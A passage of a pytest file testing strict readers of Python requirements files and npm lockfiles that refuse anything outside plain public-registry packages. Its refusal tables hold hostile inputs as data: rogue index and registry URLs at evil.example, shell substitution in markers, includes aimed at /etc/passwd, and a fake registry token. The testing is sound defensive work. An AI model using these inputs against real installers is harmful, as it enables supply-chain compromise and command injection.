"""Slice AV, task 3: the strict readers of what a check may install (`conductor/deps.py`, docs/install-packages.md).

Everything these readers accept is sent to a public registry, and everything they refuse is a project that cannot be installed under option A (no setup code, public registries only, none of a
project's own pip or npm settings). So the tests are mostly a long table of what is refused, each with the file and the line, and a few of what is accepted, including this repository's own files.
"""

from __future__ import annotations

import json
import os
import subprocess
from pathlib import Path

import pytest

from skillforge.conductor import deps
from skillforge.conductor.deps import DepsRefused, edits_dependencies, read_node, read_python

HASH = "sha256:" + "ab" * 32


def write(root: Path, rel: str, text: str | bytes) -> Path:
    path = root / rel
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(text if isinstance(text, bytes) else text.encode("utf-8"))
    return path


def refused(call, *args) -> DepsRefused:
    with pytest.raises(DepsRefused) as caught:
        call(*args)
    return caught.value


# ---- Python: what is accepted ---------------------------------------------------------------------------------------------------------------


def test_python_reads_a_plain_file(tmp_path: Path):
    write(tmp_path, "requirements.txt", "# the project's packages\n\nFlask==3.0.0\nrequests[security,socks]>=2.0, <3  # newest 2\npytest == 9.2.0 ; python_version >= '3.9'\n")
    found = read_python(tmp_path, "")
    assert found.text == "flask==3.0.0\npytest==9.2.0 ; python_version >= '3.9'\nrequests[security,socks]>=2.0,<3\n"  # canonical names, no spaces in a specifier, sorted, no comment
    assert (found.packages, found.floating, found.has_pytest, found.files) == (3, True, True, ("requirements.txt",))


def test_python_this_repositorys_own_layout(tmp_path: Path):
    write(tmp_path, "backend/requirements.txt", "anthropic==2.9.0\npydantic==2.14.3\nfastapi==0.165.0\n")
    write(tmp_path, "backend/requirements-dev.txt", "-r requirements.txt\npytest==9.2.0\nhttpx==0.28.1\n")
    found = read_python(tmp_path, "backend")
    assert found.packages == 5 and found.floating is False and found.has_pytest is True
    assert found.files == ("backend/requirements-dev.txt", "backend/requirements.txt")
    assert found.text.splitlines() == ["anthropic==2.9.0", "fastapi==0.165.0", "httpx==0.28.1", "pydantic==2.14.3", "pytest==9.2.0"]


def test_python_every_top_level_requirements_file_is_merged_and_repeats_are_one(tmp_path: Path):
    write(tmp_path, "requirements.txt", "a==1\nb==2\n")
    write(tmp_path, "requirements_test.txt", "b==2\nc==3\n")
    write(tmp_path, "notes.txt", "this is not read\n")
    found = read_python(tmp_path, "")
    assert found.text == "a==1\nb==2\nc==3\n" and found.packages == 3
    assert found.files == ("requirements.txt", "requirements_test.txt")


def test_python_names_are_spelled_one_way_so_the_cache_key_does_not_depend_on_spelling(tmp_path: Path):
    write(tmp_path, "requirements.txt", "Flask_Login==0.6.3\nflask.login==0.6.3\nFLASK-LOGIN==0.6.3\n")
    assert read_python(tmp_path, "").text == "flask-login==0.6.3\n"


def test_python_hashes_are_kept_and_mean_pinned(tmp_path: Path):
    write(tmp_path, "requirements.txt", f"pkg>=1 --hash={HASH} --hash=sha256:{'cd' * 32}\n")
    found = read_python(tmp_path, "")
    assert found.floating is False  # pip checks the hashes, so the content is fixed whatever the version limit says
    assert found.text == f"pkg>=1 --hash={HASH} --hash=sha256:{'cd' * 32}\n"


@pytest.mark.parametrize("line", ["requests>=2", "requests", "requests~=2.1", "requests==2.*", "requests!=2.0", "requests<3"])
def test_python_a_list_with_any_line_not_pinned_exactly_is_floating(tmp_path: Path, line: str):
    write(tmp_path, "requirements.txt", f"flask==3.0.0\n{line}\n")
    assert read_python(tmp_path, "").floating is True


def test_python_two_different_exact_versions_of_one_package_are_refused(tmp_path: Path):
    write(tmp_path, "requirements.txt", "a==1\n")
    write(tmp_path, "requirements-dev.txt", "A==2\n")
    assert "two different" in " ".join(refused(read_python, tmp_path, "").reasons)


def test_python_an_include_inside_the_folder_is_followed(tmp_path: Path):
    write(tmp_path, "requirements.txt", "-r reqs/base.txt\n--requirement=reqs/more.txt\n")
    write(tmp_path, "reqs/base.txt", "a==1\n")
    write(tmp_path, "reqs/more.txt", "-r base.txt\nb==2\n")  # a relative include is relative to the file that holds it
    assert read_python(tmp_path, "").text == "a==1\nb==2\n"


# ---- Python: Windows files (review focus 1) -------------------------------------------------------------------------------------------------

LF = "flask==3.0\nrequests >=2 ; python_version >= '3.9'\n\tpytest==9.2.0  # test\n"
WINDOWS = "\ufeffflask==3.0\r\nrequests \\\r\n  >=2 ; python_version >= '3.9'\r\n\tpytest==9.2.0  # test\r\n"


def test_python_a_windows_file_reads_the_same_as_the_unix_one(tmp_path: Path):
    write(tmp_path / "a", "requirements.txt", LF)
    write(tmp_path / "b", "requirements.txt", WINDOWS)  # a byte-order mark, carriage returns, a backslash continuation and a tab
    assert read_python(tmp_path / "a", "").text == read_python(tmp_path / "b", "").text == "flask==3.0\npytest==9.2.0\nrequests>=2 ; python_version >= '3.9'\n"


def test_python_a_refusal_names_the_right_line_in_a_windows_file(tmp_path: Path):
    write(tmp_path, "requirements.txt", WINDOWS + "--index-url https://evil.example/simple\r\n")
    reasons = " ".join(refused(read_python, tmp_path, "").reasons)
    assert "requirements.txt line 5" in reasons  # the continuation joined two physical lines, and the next logical line is the fifth


def test_python_a_file_that_is_not_utf8_is_refused(tmp_path: Path):
    write(tmp_path, "requirements.txt", b"flask==3.0\n\xff\xfe\x00bad\n")
    assert "UTF-8" in " ".join(refused(read_python, tmp_path, "").reasons)


# ---- Python: what is refused ----------------------------------------------------------------------------------------------------------------

REFUSED_LINES = [
    "--index-url https://x.example/simple", "--extra-index-url https://x.example", "-i https://x.example", "-f ./wheels", "--find-links x", "-e .", "-e git+https://x.example/y.git#egg=y",
    "--editable .", "--trusted-host x.example", "--pre", "--no-binary :all:", "--only-binary :none:", "-c constraints.txt", "--constraint c.txt", "--use-feature=fast-deps",
    "--prefer-binary", "--no-index", "https://example.com/pkg-1.0-py3-none-any.whl", "pkg @ https://example.com/pkg.whl", "pkg@https://example.com/pkg.whl",
    "git+https://github.com/x/y.git", "svn+https://x.example/repo", "./local", "../x", "/abs/path", "C:\\x\\y.whl", "file:///x/y.whl", "my pkg==1", "p\u00e4ckage==1", "pkg===1",
    "pkg==1 .2", "pkg==", "==1", "[extra]==1", "pkg[extra==1", "pkg>=1,", "pkg>=1,,<2", "-r", "-r ", "pkg --global-option=x", "pkg==1 --install-option=x", "pkg==1 --hash=md5:abc",
    "pkg==1 --hash=sha256:short", "${HOME}/x", "pkg==${V}", "pkg==1; os_name == 'x'; extra", "pkg==1 ; $(touch x)", "pkg==1 ; `id`", "-", "--",
    # near misses of the hash rule and the marker rule: the nearest thing that is NOT allowed (sha1, a short sha256), and characters a marker has no use for
    "pkg==1 --hash=sha1:" + "ab" * 20, "pkg==1 --hash=sha256:" + "ab" * 20, "pkg==1 ; os_name == 'a@b'", "pkg==1 ; os_name == 'x:y'", "pkg==1 ; os_name == 'x/y'", "pkg==1 ; os_name == 'a|b'",
    "pkg==1 ; os_name == 'a&b'",
    # a marker is a condition, never a place for an option: pip's own parser reads `-e .` and `-C x=y` after a marker as options (the independent review's first Minor)
    'pkg==1 ; python_version > "3" -e .', "pkg==1 ; a -C x=y", "pkg==1 ; a -", "pkg==1 ; a == 'b' -r other.txt",
    # characters that look like nothing but that Python's split() (and pip's splitlines()) treat as white space or as a line end: only the printable check refuses them
    "pkg==1" + chr(0xA0), "pkg==1" + chr(0x0B), "pkg==1" + chr(0x1C), "pkg==1" + chr(0x85), "pkg==1" + chr(0x2028), "pkg\x00==1", "a" * 150 + "==1",
]


@pytest.mark.parametrize("line", REFUSED_LINES)
def test_python_refuses_a_line_that_is_not_a_plain_requirement(tmp_path: Path, line: str):
    write(tmp_path, "requirements.txt", f"flask==3.0\n{line}\n")
    error = refused(read_python, tmp_path, "")
    assert "requirements.txt line 2" in " ".join(error.reasons)


def test_python_a_refusal_never_repeats_hostile_characters(tmp_path: Path):
    write(tmp_path, "requirements.txt", "--index-url \x1b[31mhttps://evil.example/\u202esimple\n")
    shown = " ".join(refused(read_python, tmp_path, "").reasons)
    assert "\x1b" not in shown and "\u202e" not in shown and shown.isprintable()


def test_python_refusals_are_listed_up_to_ten_and_the_rest_counted(tmp_path: Path):
    write(tmp_path, "requirements.txt", "".join(f"-e ./p{i}\n" for i in range(25)))
    reasons = refused(read_python, tmp_path, "").reasons
    assert len(reasons) == 11 and "15 more" in reasons[-1]


def test_python_no_requirements_file_is_refused(tmp_path: Path):
    write(tmp_path, "setup.py", "print('x')\n")
    assert "no requirements" in " ".join(refused(read_python, tmp_path, "").reasons).lower()


def test_python_a_folder_that_is_not_plain_is_refused(tmp_path: Path):
    for folder in ("../x", "/abs", "a/../b", "C:/x", "a\x00b"):
        refused(read_python, tmp_path, folder)


# ---- Python: includes that point elsewhere (review focus 2) ---------------------------------------------------------------------------------


@pytest.mark.parametrize("include", ["../outside.txt", "/etc/passwd", "C:/x/y.txt", "nested/../../outside.txt", "$HOME/x.txt", "${REQS}/x.txt", "missing.txt", "a b.txt", "reqs/"])
def test_python_an_include_that_leaves_the_folder_or_is_odd_is_refused_and_nothing_outside_is_read(tmp_path: Path, include: str):
    write(tmp_path, "outside.txt", "evil==1\n")  # a file one level up from the folder that is read: it must never be opened
    write(tmp_path, "proj/requirements.txt", f"flask==3.0\n-r {include}\n")
    error = refused(read_python, tmp_path / "proj", "")
    assert "evil" not in " ".join(error.reasons)
    assert "requirements.txt line 2" in " ".join(error.reasons)


def folder_link(link: Path, target: Path) -> None:
    """A folder that is really somewhere else: a symbolic link, or on Windows (where that needs a privilege) a junction, which needs none."""
    try:
        link.symlink_to(target, target_is_directory=True)
        return
    except OSError:
        pass
    if os.name == "nt":
        done = subprocess.run(["cmd", "/c", "mklink", "/J", str(link), str(target)], capture_output=True)
        if done.returncode == 0:
            return
    pytest.skip("this account may create neither a symbolic link nor a junction")


def test_python_an_include_through_a_link_is_refused(tmp_path: Path):
    real = tmp_path / "real"
    write(real, "base.txt", "a==1\n")
    write(tmp_path / "proj", "requirements.txt", "-r linked/base.txt\n")
    folder_link(tmp_path / "proj" / "linked", real)
    reasons = " ".join(refused(read_python, tmp_path / "proj", "").reasons)
    assert "link" in reasons.lower() and "requirements.txt line 1" in reasons


def test_python_a_chosen_folder_that_is_a_link_is_refused_and_so_is_one_beside_it(tmp_path: Path):
    real = tmp_path / "real"
    write(real, "requirements.txt", "a==1\n")
    folder_link(tmp_path / "linked", real)
    assert "link" in " ".join(refused(read_python, tmp_path, "linked").reasons).lower()
    write(real, "package.json", "{}")
    assert "link" in " ".join(refused(read_node, tmp_path, "linked").reasons).lower()


def test_python_a_requirements_file_that_is_itself_a_link_is_refused(tmp_path: Path):
    write(tmp_path, "elsewhere.txt", "a==1\n")
    try:
        (tmp_path / "proj").mkdir()
        (tmp_path / "proj" / "requirements.txt").symlink_to(tmp_path / "elsewhere.txt")
    except OSError:
        pytest.skip("this account cannot make symbolic links")
    refused(read_python, tmp_path / "proj", "")


def test_python_a_loop_of_includes_is_refused(tmp_path: Path):
    write(tmp_path, "requirements.txt", "-r other.txt\n")
    write(tmp_path, "other.txt", "-r requirements.txt\n")
    assert "itself" in " ".join(refused(read_python, tmp_path, "").reasons)


def test_python_includes_may_go_three_levels_deep_and_no_further(tmp_path: Path):
    write(tmp_path, "requirements.txt", "-r l1.txt\n")
    write(tmp_path, "l1.txt", "-r l2.txt\n")
    write(tmp_path, "l2.txt", "-r l3.txt\n")
    write(tmp_path, "l3.txt", "a==1\n")
    assert read_python(tmp_path, "").text == "a==1\n"
    write(tmp_path, "l3.txt", "-r l4.txt\n")
    write(tmp_path, "l4.txt", "a==1\n")
    assert "deep" in " ".join(refused(read_python, tmp_path, "").reasons)


# ---- Python: bounds -------------------------------------------------------------------------------------------------------------------------


def test_python_more_than_two_thousand_requirements_are_refused(tmp_path: Path):
    write(tmp_path, "requirements.txt", "".join(f"p{i}==1\n" for i in range(2001)))
    assert "2,000" in " ".join(refused(read_python, tmp_path, "").reasons)


def test_python_a_file_over_the_size_limit_is_refused_before_it_is_read(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(deps, "REQ_FILE_MAX", 100)
    write(tmp_path, "requirements.txt", "a==1\n" * 100)
    assert "is too large (500 bytes; the most is 100)" in " ".join(refused(read_python, tmp_path, "").reasons)  # says how large it is: it was measured, not read


def test_python_more_than_twenty_requirements_files_are_refused(tmp_path: Path):
    for i in range(21):
        write(tmp_path, f"requirements{i}.txt", "a==1\n")
    assert "20" in " ".join(refused(read_python, tmp_path, "").reasons)


def test_python_more_than_twenty_files_in_the_folder_are_refused_before_any_of_them_is_read(tmp_path: Path):
    for i in range(21):
        write(tmp_path, f"requirements{i}.txt", "-e .\n")  # each would be refused for its own line if it were read
    assert list(refused(read_python, tmp_path, "").reasons) == ["There are more than 20 requirements files in the chosen folder."]


# ---- Python: the real limits, and the second line of defence behind each rule (found by the deliberate breaks) --------------------------------


def padded(total: int, head: str = "a==1\n") -> str:
    """`head`, then comment lines, in exactly `total` bytes (a comment is no requirement, and each line is far under the line limit)."""
    parts, rest = [head], total - len(head)
    while rest > 0:
        step = min(rest, 100)
        parts.append("#" * (step - 1) + "\n")
        rest -= step
    return "".join(parts)


def test_python_a_requirements_file_may_be_two_hundred_thousand_bytes_and_not_one_more(tmp_path: Path):
    write(tmp_path, "requirements.txt", padded(200_000))
    assert read_python(tmp_path, "").packages == 1
    write(tmp_path, "requirements.txt", padded(200_001))
    assert "is too large (200,001 bytes; the most is 200,000)" in " ".join(refused(read_python, tmp_path, "").reasons)


def test_python_a_line_may_be_a_thousand_characters_and_not_one_more(tmp_path: Path):
    write(tmp_path, "requirements.txt", "a==1\n#" + "x" * 999 + "\n")
    assert read_python(tmp_path, "").packages == 1
    write(tmp_path, "requirements.txt", "a==1\n#" + "x" * 1000 + "\n")
    assert "requirements.txt line 2: the line is longer than 1000 characters" in " ".join(refused(read_python, tmp_path, "").reasons)


@pytest.mark.parametrize("include", ["../outside.txt", "/etc/passwd", "C:/x/y.txt", "nested/../../outside.txt", "$HOME/x.txt", "${REQS}/x.txt", "a b.txt", "reqs/"])
def test_python_an_odd_include_is_refused_as_not_a_plain_path_before_any_file_is_looked_for(tmp_path: Path, include: str):
    write(tmp_path, "proj/requirements.txt", f"flask==3.0\n-r {include}\n")  # the file reader would refuse these too; this says the path rule did it first
    assert "plain relative path" in " ".join(refused(read_python, tmp_path / "proj", "").reasons)


def test_python_a_hyphen_inside_a_markers_value_or_name_is_fine(tmp_path: Path):
    write(tmp_path, "requirements.txt", 'pkg==1 ; platform_release == "5.4.0-1-amd64" and sys_platform != "win-32"\nother==2 ; python_version >= "3.8"\n')
    assert read_python(tmp_path, "").packages == 2


@pytest.mark.parametrize("include", ["notes/deploy", "deploy.md", "base.in", "base.txt.bak", "txt", "reqs/base.cfg"])
def test_python_an_include_must_be_a_txt_file(tmp_path: Path, include: str):
    # `-r notes/deploy` would read an ordinary file, perhaps with a token in it, and send each line to the registry as a package name (the independent review's second Minor): the file EXISTS here,
    # so only its name can be at fault
    write(tmp_path, "requirements.txt", f"flask==3.0\n-r {include}\n")
    write(tmp_path, include, "token-0123456789==1\n")
    reasons = " ".join(refused(read_python, tmp_path, "").reasons)
    assert "must be a .txt file" in reasons and "token" not in reasons and "requirements.txt line 2" in reasons


@pytest.mark.parametrize("include", ["base.txt", "reqs/base.txt", "reqs/Base.TXT", "deeper/er/base.Txt"])
def test_python_an_include_that_is_a_txt_file_in_any_letter_case_is_followed(tmp_path: Path, include: str):
    write(tmp_path, "requirements.txt", f"flask==3.0\n-r {include}\n")
    write(tmp_path, include, "a==1\n")
    assert read_python(tmp_path, "").text == "a==1\nflask==3.0\n"


def test_python_an_include_written_with_a_backslash_is_the_same_file(tmp_path: Path):
    write(tmp_path, "requirements.txt", "-r reqs\\base.txt\n")
    write(tmp_path, "reqs/base.txt", "a==1\n")
    found = read_python(tmp_path, "")
    assert found.text == "a==1\n" and found.files == ("reqs/base.txt", "requirements.txt")


def test_python_has_pytest_only_when_a_requirement_is_named_pytest(tmp_path: Path):
    write(tmp_path, "requirements.txt", "flask==3.0\npytest-cov==5.0\n")
    assert read_python(tmp_path, "").has_pytest is False  # a plugin is not pytest
    write(tmp_path, "requirements.txt", "flask==3.0\nPyTest>=8\n")
    assert read_python(tmp_path, "").has_pytest is True  # spelled any way


def test_python_one_package_pinned_to_different_versions_under_different_markers_is_allowed(tmp_path: Path):
    write(tmp_path, "requirements.txt", "numpy==1.26.4 ; python_version < '3.10'\nnumpy==2.0.0 ; python_version >= '3.10'\n")
    found = read_python(tmp_path, "")
    assert found.packages == 2 and found.floating is False


def test_python_a_version_with_a_second_limit_is_not_a_pin(tmp_path: Path):
    write(tmp_path, "requirements.txt", "pkg==1.0,!=1.0.1\n")
    assert read_python(tmp_path, "").floating is True  # what it installs can still change: it is not one exact version


def test_python_a_comment_that_ends_with_a_backslash_does_not_join_the_line_after_it(tmp_path: Path):
    write(tmp_path, "requirements.txt", "# see the notes \\\nflask==3.0\n   # indented too \\\nrequests==2.0\n")
    assert read_python(tmp_path, "").text == "flask==3.0\nrequests==2.0\n"


def test_python_a_file_with_old_mac_line_endings_is_read_line_by_line(tmp_path: Path):
    write(tmp_path, "requirements.txt", b"flask==3.0\rrequests==2.0\r")
    assert read_python(tmp_path, "").text == "flask==3.0\nrequests==2.0\n"


def test_python_a_tab_is_white_space_like_a_space(tmp_path: Path):
    write(tmp_path, "requirements.txt", "flask\t>=\t3.0\n")
    assert read_python(tmp_path, "").text == "flask>=3.0\n"


def test_python_a_requirements_file_with_a_second_name_on_disk_is_refused(tmp_path: Path):
    write(tmp_path, "elsewhere.txt", "a==1\n")
    (tmp_path / "proj").mkdir()
    try:
        os.link(tmp_path / "elsewhere.txt", tmp_path / "proj" / "requirements.txt")
    except OSError:
        pytest.skip("this file system cannot make a hard link")
    assert "hard link" in " ".join(refused(read_python, tmp_path / "proj", "").reasons)


def test_python_a_requirements_txt_that_is_a_folder_is_refused_as_not_a_file(tmp_path: Path):
    (tmp_path / "requirements.txt").mkdir()
    assert "is not a file" in " ".join(refused(read_python, tmp_path, "").reasons)


# ---- Node -----------------------------------------------------------------------------------------------------------------------------------

OK_INTEGRITY = "sha512-" + "A" * 86 + "=="


def package(name: str, version: str = "1.0.0", **more) -> dict:
    return {"version": version, "resolved": f"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz", "integrity": OK_INTEGRITY, **more}


def lockfile(packages: dict | None = None, version: int = 3, **top) -> str:
    body = {"": {"name": "app", "version": "1.0.0", "dependencies": {"left-pad": "^1.3.0"}}, "node_modules/left-pad": package("left-pad")}
    body.update(packages or {})
    return json.dumps({"name": "app", "lockfileVersion": version, "requires": True, "packages": body, **top})


def node_project(root: Path, lock: str | None = None, pkg: str | None = None, folder: str = "") -> None:
    base = f"{folder}/" if folder else ""
    write(root, f"{base}package.json", pkg if pkg is not None else json.dumps({"name": "app", "version": "1.0.0", "dependencies": {"left-pad": "^1.3.0"}}))
    if lock is not None:
        write(root, f"{base}package-lock.json", lock)


@pytest.mark.parametrize("version", [2, 3])
def test_node_reads_a_lockfile_of_version_two_and_three(tmp_path: Path, version: int):
    node_project(tmp_path, lockfile({"node_modules/b": package("b", hasInstallScript=True), "node_modules/c": package("c", hasInstallScript=True)}, version=version))
    found = read_node(tmp_path, "")
    assert (found.packages, found.install_scripts, found.files) == (3, 2, ("package.json", "package-lock.json"))
    assert json.loads(found.package_json)["name"] == "app" and json.loads(found.lock)["lockfileVersion"] == version


def test_node_in_a_sub_folder_and_a_bundled_package_without_an_address(tmp_path: Path):
    bundled = {"version": "1.0.0", "inBundle": True}  # inside another package's tarball: npm ci needs no address for it
    node_project(tmp_path, lockfile({"node_modules/a/node_modules/b": bundled}), folder="web")
    found = read_node(tmp_path, "web")
    assert found.files == ("web/package.json", "web/package-lock.json") and found.packages == 2


def test_node_a_npmrc_beside_the_files_is_neither_read_nor_kept(tmp_path: Path):
    node_project(tmp_path, lockfile())
    write(tmp_path, ".npmrc", "registry=https://evil.example/\n//evil.example/:_authToken=SECRET\nignore-scripts=false\n")
    found = read_node(tmp_path, "")
    assert b"evil" not in found.package_json + found.lock and found.files == ("package.json", "package-lock.json")


def test_node_no_lockfile_is_refused_with_the_reason(tmp_path: Path):
    node_project(tmp_path)
    assert "package-lock.json" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_no_package_json_is_refused(tmp_path: Path):
    write(tmp_path, "package-lock.json", lockfile())
    assert "package.json" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_lockfile_version_one_is_refused(tmp_path: Path):
    node_project(tmp_path, json.dumps({"name": "app", "lockfileVersion": 1, "dependencies": {}}))
    assert "version" in " ".join(refused(read_node, tmp_path, "").reasons).lower()


def test_node_workspaces_are_refused(tmp_path: Path):
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "workspaces": ["packages/*"]}))
    assert "workspaces" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("text", ["", "not json", "[]", '"x"', "null", "{", '{"lockfileVersion": 3}', '{"lockfileVersion": 3, "packages": []}'])
def test_node_a_lockfile_that_is_not_a_lockfile_is_refused(tmp_path: Path, text: str):
    node_project(tmp_path, text)
    refused(read_node, tmp_path, "")


@pytest.mark.parametrize("text", ["", "not json", "[]", "null", "{"])
def test_node_a_package_json_that_is_not_an_object_is_refused(tmp_path: Path, text: str):
    node_project(tmp_path, lockfile(), pkg=text)
    refused(read_node, tmp_path, "")


# review focus 3: a lockfile built to look public
@pytest.mark.parametrize(
    "resolved",
    [
        "file:../x", "git+https://github.com/a/b.git", "git+ssh://git@github.com/a/b.git", "http://registry.npmjs.org/x/-/x-1.tgz", "https://evil.example/x-1.tgz",
        "https://registry.npmjs.org.evil.example/x/-/x-1.tgz", "https://registry.npmjs.org@evil.example/x/-/x-1.tgz", "https://user:pw@registry.npmjs.org/x/-/x-1.tgz",
        "https://registry.npmjs.org:444/x/-/x-1.tgz", "https://REGISTRY.npmjs.org.evil.example/x", "//registry.npmjs.org/x", "registry.npmjs.org/x", "", "https://registry.npmjs.org/x y",
        "https://registry.npmjs.org/x\n", "ftp://registry.npmjs.org/x", "https://registry.npmjs.org\\@evil.example/x", "https://registry.npmjs.org/../../x",
        # an empty piece of the path, and a "." or ".." written with percent signs (a server may decode them): the path may not climb or be empty
        "https://registry.npmjs.org/x//-/x-1.tgz", "https://registry.npmjs.org//x", "https://registry.npmjs.org/%2e%2e/x", "https://registry.npmjs.org/x/%2E%2E/y", "https://registry.npmjs.org/%2e/x",
    ],
)
def test_node_a_package_that_is_not_from_the_public_registry_is_refused(tmp_path: Path, resolved: str):
    node_project(tmp_path, lockfile({"node_modules/x": {**package("x"), "resolved": resolved}}))
    refused(read_node, tmp_path, "")


def test_node_the_registry_host_is_matched_in_any_letter_case(tmp_path: Path):
    node_project(tmp_path, lockfile({"node_modules/x": {**package("x"), "resolved": "https://Registry.NPMJS.org/x/-/x-1.0.0.tgz"}}))
    assert read_node(tmp_path, "").packages == 2  # left-pad and x: the project's own entry ("") is not a package


@pytest.mark.parametrize("entry", [{"version": "1.0.0", "resolved": "https://registry.npmjs.org/x/-/x-1.0.0.tgz"}, {"version": "1.0.0"}, {"link": True, "resolved": "packages/x"}, "not an object", 5, None, {"version": "1.0.0", "integrity": OK_INTEGRITY}, {**package("x"), "link": True}])
def test_node_an_entry_without_integrity_without_an_address_that_is_a_link_or_not_an_object_is_refused(tmp_path: Path, entry):
    node_project(tmp_path, lockfile({"node_modules/x": entry}))
    refused(read_node, tmp_path, "")


@pytest.mark.parametrize("integrity", ["", "md5-abc", "sha512-", "sha512-not base64!", "sha512-" + "A" * 5000, 5])
def test_node_an_integrity_that_is_not_a_hash_is_refused(tmp_path: Path, integrity):
    node_project(tmp_path, lockfile({"node_modules/x": {**package("x"), "integrity": integrity}}))
    refused(read_node, tmp_path, "")


def test_node_a_lockfile_over_the_size_limit_is_refused_in_words(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    monkeypatch.setattr(deps, "LOCK_MAX", 500)
    node_project(tmp_path, lockfile({f"node_modules/p{i}": package(f"p{i}") for i in range(20)}))
    assert "too large" in " ".join(refused(read_node, tmp_path, "").reasons).lower()


def test_node_more_than_twenty_thousand_packages_are_refused(tmp_path: Path):
    many = {f"node_modules/p{i}": {"version": "1.0.0", "inBundle": True} for i in range(20_001)}
    node_project(tmp_path, lockfile(many))
    assert "20,000" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_json_nested_ten_thousand_deep_is_refused_not_a_crash(tmp_path: Path):
    node_project(tmp_path, "[" * 10_000 + "]" * 10_000)
    refused(read_node, tmp_path, "")
    node_project(tmp_path, lockfile(), pkg='{"a":' * 10_000 + "1" + "}" * 10_000)
    refused(read_node, tmp_path, "")


# ---- Node: the real limits, and each rule when nothing else would refuse the same input (found by the deliberate breaks) ---------------------


def nested(levels: int) -> list:
    value: list = []
    for _ in range(levels - 1):
        value = [value]
    return value


def test_node_json_may_nest_sixty_four_levels_and_not_more(tmp_path: Path):
    # the file's own object is the first level, so a list of 63 levels inside it makes 64 (100 deep would not crash Python's own parser: the refusal is ours)
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "deep": nested(63)}))
    assert read_node(tmp_path, "").packages == 1
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "deep": nested(64)}))
    assert "nested too deeply" in " ".join(refused(read_node, tmp_path, "").reasons)
    node_project(tmp_path, lockfile(deep=nested(64)))
    assert "nested too deeply" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_package_json_may_be_a_million_bytes_and_not_one_more(tmp_path: Path):
    base = json.dumps({"name": "app", "pad": ""})
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "pad": "x" * (1_000_000 - len(base))}))
    assert read_node(tmp_path, "").packages == 1
    node_project(tmp_path, lockfile(), pkg=json.dumps({"name": "app", "pad": "x" * (1_000_001 - len(base))}))
    assert "is too large (1,000,001 bytes; the most is 1,000,000)" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_a_lockfile_may_be_twelve_million_bytes_and_not_one_more(tmp_path: Path):
    base = lockfile(pad="")
    node_project(tmp_path, lockfile(pad="x" * (12_000_000 - len(base))))
    assert read_node(tmp_path, "").packages == 1
    node_project(tmp_path, lockfile(pad="x" * (12_000_001 - len(base))))
    assert "is too large (12,000,001 bytes; the most is 12,000,000)" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("constant", ["NaN", "Infinity", "-Infinity"])
def test_node_a_constant_that_is_not_json_is_refused_in_words(tmp_path: Path, constant: str):
    node_project(tmp_path, lockfile(), pkg='{"name": "app", "x": ' + constant + "}")
    assert "not valid JSON" in " ".join(refused(read_node, tmp_path, "").reasons)
    node_project(tmp_path, lockfile().replace('"requires": true', '"requires": ' + constant))
    assert "not valid JSON" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("number", ["1e999", "-1e999", "1E400", "1e309", "-1.5e309", "9" * 400 + ".0"])
def test_node_a_number_too_large_for_a_float_is_refused_in_words_and_never_crashes(tmp_path: Path, number: str):
    # Python reads `1e999` as infinity WITHOUT calling the hook for NaN and Infinity, and writing infinity back out is an error: the independent review's I3 (it crashed the check's preview)
    node_project(tmp_path, lockfile(), pkg='{"name": "app", "x": ' + number + "}")
    assert "not valid JSON" in " ".join(refused(read_node, tmp_path, "").reasons)
    node_project(tmp_path, lockfile({"node_modules/x": {**package("x"), "weird": 0}}).replace('"weird": 0', '"weird": ' + number))
    assert "not valid JSON" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("number", ["1e308", "-1.7976931348623157e308", "5e-324", "0.0", "-0.0", "12345678901234567890"])
def test_node_a_large_number_that_does_fit_is_read_and_kept(tmp_path: Path, number: str):
    node_project(tmp_path, lockfile({"node_modules/x": {**package("x"), "weird": 0}}).replace('"weird": 0', '"weird": ' + number))
    found = read_node(tmp_path, "")
    assert found.packages == 2 and json.loads(found.lock)["packages"]["node_modules/x"]["weird"] == json.loads(number)


def test_node_the_lockfile_is_written_again_with_only_the_parts_that_were_checked(tmp_path: Path):
    node_project(tmp_path, lockfile(dependencies={"left-pad": {"version": "1.3.0"}}, evil="https://evil.example/"))
    assert sorted(json.loads(read_node(tmp_path, "").lock)) == ["lockfileVersion", "name", "packages", "requires"]


@pytest.mark.parametrize("own", [{"name": "app", "workspaces": ["packages/*"]}, "a string", None, [], 7])
def test_node_a_lockfile_whose_own_entry_has_workspaces_or_is_not_an_object_is_refused(tmp_path: Path, own):
    node_project(tmp_path, lockfile({"": own}))
    assert "workspaces" in " ".join(refused(read_node, tmp_path, "").reasons)


@pytest.mark.parametrize("key", ["packages/x", "node_modules/../x", "node_modules/x/../../y", "node_modules/", "node_modules/a b", "x", "node_modules/" + "a" * 300])
def test_node_a_lockfile_key_that_is_not_a_plain_node_modules_path_is_refused(tmp_path: Path, key: str):
    node_project(tmp_path, lockfile({key: package("x")}))  # a perfectly good package under a bad name: only the key can be at fault
    assert "node_modules path" in " ".join(refused(read_node, tmp_path, "").reasons)


def test_node_a_bundled_package_needs_no_address_or_hash_but_a_bad_address_is_still_refused(tmp_path: Path):
    node_project(tmp_path, lockfile({"node_modules/x": {"version": "1.0.0", "inBundle": True}}))
    assert read_node(tmp_path, "").packages == 2
    node_project(tmp_path, lockfile({"node_modules/x": {"version": "1.0.0", "inBundle": True, "resolved": "https://evil.example/x.tgz"}}))
    refused(read_node, tmp_path, "")
    node_project(tmp_path, lockfile({"node_modules/x": {"version": "1.0.0", "inBundle": "yes"}}))  # only the real `true` counts
    refused(read_node, tmp_path, "")


# ---- Node: a package asked for by an address (the independent review's Critical: `npm ci` builds its tree from package.json BEFORE it compares with the lockfile, so a dependency whose
